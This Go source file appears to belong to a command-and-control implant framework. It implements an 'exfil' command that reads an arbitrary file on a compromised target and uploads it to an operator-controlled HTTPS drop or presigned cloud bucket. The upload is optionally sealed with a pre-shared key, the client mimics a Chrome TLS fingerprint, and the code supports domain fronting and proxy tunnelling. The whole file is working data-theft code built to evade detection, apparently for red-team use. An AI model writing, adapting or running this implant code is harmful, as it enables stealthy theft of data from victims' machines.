package command

import (
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/base64"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"os"
	"strings"
	"time"

	"internal/sync-mesh/pkg/lots"
	"internal/sync-mesh/pkg/node"
	"internal/sync-mesh/pkg/transport"
)

// maxExfilBytes caps a single out-of-band exfil PUT. This is a footprint/blast
// guard, not a hard protocol limit: a single command shipping hundreds of MB
// out of band is almost never what the operator intends (and buffering it — the
// seal path needs the whole file in memory — would balloon the beacon's RSS).
// Beyond the cap the command fails HONESTLY rather than silently truncating, so
// the operator splits the transfer or archives first.
const maxExfilBytes = 512 << 20 // 512 MiB

// exfilPayload is the wire shape the controller packs (base64(json)) and the
// rascal decodes. It carries only routing/knobs — the bytes it exfiltrates are
// read from File ON THE TARGET, so the mesh frame stays tiny regardless of the
// object size.
type exfilPayload struct {
	URL    string `json:"url"`              // drop endpoint (https drop-sink or presigned bucket PUT URL)
	File   string `json:"file"`             // absolute/relative path ON THE TARGET to exfiltrate
	Secret string `json:"secret,omitempty"` // sent as X-Egress-Auth (drop-sink anti-open-relay gate)
	Name   string `json:"name,omitempty"`   // suggested object name (X-Drop-Name); defaults to base(File)
	Seal   bool   `json:"seal"`             // encrypt the body with the PSK (lots.Sealer) before upload
	UA     string `json:"ua,omitempty"`     // User-Agent override (else the shared Chrome UA)
	Host   string `json:"host,omitempty"`   // SNI/Host header override (domain-fronting)
	Proxy  string `json:"proxy,omitempty"`  // upstream HTTP(S) proxy (CONNECT tunnel)
	Method string `json:"method,omitempty"` // PUT (default) or POST
}

// ExfilCommand ships a single on-target file to an out-of-band operator "drop"
// over HTTPS — independent of the mesh transport. It is the universal tier of
// the exfil capability: it works on EVERY build (including static CGO_ENABLED=0
// rascals that have no BOF object loader), and its wire behaviour is mirrored by
// the cross-platform httpdrop BOF. The client PUTs to any URL, so a presigned
// S3/GCS/Azure bucket URL (zero infrastructure, T1567.002) or an egress-deployed
// drop-sink (T1041) both work.
type ExfilCommand struct {
	node *node.Node
}

func NewExfilCommand(n *node.Node) *ExfilCommand { return &ExfilCommand{node: n} }

func (c *ExfilCommand) Name() string { return "exfil" }

func (c *ExfilCommand) Description() string {
	return "Exfiltrate one on-target file to an out-of-band HTTPS drop (PSK-sealed by default; mesh-independent)"
}

// Execute expects rawArgs = base64(json(exfilPayload)).
func (c *ExfilCommand) Execute(ctx context.Context, rawArgs string) (string, error) {
	rawArgs = strings.TrimSpace(rawArgs)
	if rawArgs == "" {
		return "", fmt.Errorf("usage: exfil <base64-json-payload>")
	}
	blob, err := base64.StdEncoding.DecodeString(rawArgs)
	if err != nil {
		return "", fmt.Errorf("exfil: decode payload: %w", err)
	}
	var p exfilPayload
	if err := json.Unmarshal(blob, &p); err != nil {
		return "", fmt.Errorf("exfil: parse payload: %w", err)
	}

	p.URL = strings.TrimSpace(p.URL)
	p.File = strings.TrimSpace(p.File)
	if p.URL == "" || p.File == "" {
		return "", fmt.Errorf("exfil: need both a drop URL and a target file")
	}
	u, err := url.Parse(p.URL)
	if err != nil || (u.Scheme != "https" && u.Scheme != "http") {
		return "", fmt.Errorf("exfil: bad drop URL (need http/https): %q", p.URL)
	}

	// --- Read the target file (bounded) ---
	fi, err := os.Stat(p.File)
	if err != nil {
		return "", fmt.Errorf("exfil: stat %s: %w", p.File, err)
	}
	if fi.IsDir() {
		return "", fmt.Errorf("exfil: %s is a directory (archive it first)", p.File)
	}
	if fi.Size() > maxExfilBytes {
		return "", fmt.Errorf("exfil: %s is %d bytes, exceeds the %d MiB out-of-band cap — archive/split it or use the mesh download path", p.File, fi.Size(), maxExfilBytes>>20)
	}
	data, err := os.ReadFile(p.File)
	if err != nil {
		return "", fmt.Errorf("exfil: read %s: %w", p.File, err)
	}
	// P4: scrub the plaintext (and any sealed buffer) before returning.
	defer scrub(data)

	// Integrity marker for offline verification — hash the PLAINTEXT so the
	// operator can confirm what landed regardless of sealing.
	sum := sha256.Sum256(data)
	plainSHA := hex.EncodeToString(sum[:])
	plainLen := len(data)

	// --- Optional PSK seal (default on) ---
	body := data
	sealed := false
	if p.Seal {
		psk := ""
		if c.node != nil {
			psk = c.node.Config().PSK
		}
		if psk == "" {
			return "", fmt.Errorf("exfil: --seal requested but this rascal has no PSK to derive a key from (build/run with a PSK, or exfil --raw)")
		}
		token, serr := lots.NewSealer(psk).Seal(data)
		if serr != nil {
			return "", fmt.Errorf("exfil: seal: %w", serr)
		}
		body = []byte(token) // base64(nonce||secretbox) — safe as an opaque object body
		defer scrub(body)
		sealed = true
	}

	// --- Build the fingerprinted client ---
	method := strings.ToUpper(strings.TrimSpace(p.Method))
	if method == "" {
		method = http.MethodPut
	}
	if method != http.MethodPut && method != http.MethodPost {
		return "", fmt.Errorf("exfil: method must be PUT or POST, got %q", method)
	}

	client, err := buildExfilClient(u, &p)
	if err != nil {
		return "", err
	}

	req, err := http.NewRequestWithContext(ctx, method, p.URL, bytes.NewReader(body))
	if err != nil {
		return "", err
	}
	req.ContentLength = int64(len(body))
	req.Header.Set("Content-Type", "application/octet-stream")
	if p.Secret != "" {
		req.Header.Set("X-Egress-Auth", p.Secret)
	}
	name := p.Name
	if name == "" {
		name = baseName(p.File)
	}
	if name != "" {
		req.Header.Set("X-Drop-Name", name)
	}
	if p.Host != "" {
		req.Host = p.Host // Host header override (SNI is handled in the client's SNI)
	}

	resp, err := client.Do(req)
	if err != nil {
		return "", fmt.Errorf("exfil: %s %s: %w", method, redactURL(u), err)
	}
	defer resp.Body.Close()
	// Drain a small amount of the response so the connection can be reused/closed
	// cleanly; the drop's body is not interesting.
	_, _ = io.Copy(io.Discard, io.LimitReader(resp.Body, 4096))
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return "", fmt.Errorf("exfil: drop returned status %d for %s", resp.StatusCode, redactURL(u))
	}

	var out strings.Builder
	fmt.Fprintf(&out, "exfil: uploaded %s (%d bytes", name, plainLen)
	if sealed {
		fmt.Fprintf(&out, ", sealed→%d", len(body))
	}
	fmt.Fprintf(&out, ") → %s [%d]\n", redactURL(u), resp.StatusCode)
	fmt.Fprintf(&out, "  sha256(plaintext): %s\n", plainSHA)
	if sealed {
		out.WriteString("  body is PSK-sealed (NaCl secretbox); open it controller-side with the engagement PSK\n")
	} else {
		out.WriteString("  ⚠ sent RAW (unsealed) — plaintext is on the wire and at rest on the drop\n")
	}
	return strings.TrimRight(out.String(), "\n"), nil
}

// buildExfilClient returns an HTTP client that presents the shared Chrome uTLS
// fingerprint for https (with optional UA/SNI/proxy overrides) and a plain
// transport for http (loopback/test drops). Mirrors staging.HTTPSChannel.client.
func buildExfilClient(u *url.URL, p *exfilPayload) (*http.Client, error) {
	const timeout = 60 * time.Second
	if u.Scheme != "https" {
		return &http.Client{Transport: transport.NewHybridRoundTripper(u.Hostname()), Timeout: timeout}, nil
	}
	sni := u.Hostname()
	if strings.TrimSpace(p.Host) != "" {
		sni = strings.TrimSpace(p.Host)
	}
	rt := transport.NewUTLSRoundTripper(sni)
	if strings.TrimSpace(p.UA) != "" {
		rt.SetUserAgent(strings.TrimSpace(p.UA))
	}
	if px := strings.TrimSpace(p.Proxy); px != "" {
		pu, err := url.Parse(px)
		if err != nil {
			return nil, fmt.Errorf("exfil: bad proxy URL: %w", err)
		}
		rt.SetProxy(pu)
	}
	return rt.StdClient(timeout), nil
}

// scrub zeroes a byte slice so plaintext/sealed material does not linger in the
// beacon heap after the command returns (P4, best-effort — the GC may already
// have copied it).
func scrub(b []byte) {
	for i := range b {
		b[i] = 0
	}
}

// baseName returns the final path element for either separator style, without
// importing platform-specific path logic (the target's OS may differ from ours).
func baseName(p string) string {
	p = strings.TrimRight(p, `/\`)
	if i := strings.LastIndexAny(p, `/\`); i >= 0 {
		return p[i+1:]
	}
	return p
}

// redactURL drops the query string (presigned-URL signatures/tokens live there)
// so a drop URL never leaks its credential into command output or logs.
func redactURL(u *url.URL) string {
	r := *u
	r.RawQuery = ""
	r.Fragment = ""
	return r.String()
}
